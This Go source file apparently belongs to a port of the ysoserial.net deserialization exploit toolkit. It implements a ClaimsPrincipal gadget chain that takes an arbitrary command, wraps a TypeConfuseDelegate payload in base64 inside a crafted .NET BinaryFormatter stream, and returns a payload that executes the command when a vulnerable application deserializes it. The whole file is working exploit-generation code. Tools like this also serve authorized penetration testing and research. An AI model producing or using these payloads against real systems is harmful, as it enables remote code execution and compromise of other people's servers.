package gadgetchains

import (
	"encoding/base64"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type ClaimsPrincipal struct {
	*types.SerializedStream
}

func (g *ClaimsPrincipal) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *ClaimsPrincipal) Generate(cmd string) (ISerializedStream, error) {
	tcd := &TypeConfuseDelegate{}
	innerStream, err := tcd.Generate(cmd)
	if err != nil {
		return nil, err
	}

	stream := types.NewSerializedStream()
	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(&types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       1,
			Name:        "System.Security.Claims.ClaimsPrincipal",
			MemberNames: []string{"m_serializedClaimsIdentities"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.BinaryType_String},
		},
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 5, String: base64.StdEncoding.EncodeToString(innerStream.GetStream().ToBytes())},
		},
	})
	stream.AddRecord(&types.MessageEnd{})
	return &ClaimsPrincipal{stream}, nil
}
